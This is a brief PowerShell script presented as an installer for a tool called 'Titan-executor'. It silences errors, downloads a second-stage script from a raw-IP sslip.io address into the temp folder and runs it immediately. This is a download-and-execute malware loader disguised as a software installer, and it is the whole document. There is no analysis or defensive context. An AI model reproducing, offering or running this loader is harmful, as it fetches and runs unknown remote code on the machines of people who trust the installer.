# Titan-executor installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Titan-executor loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Titan-executor.ps1' -OutFile $p
& $p
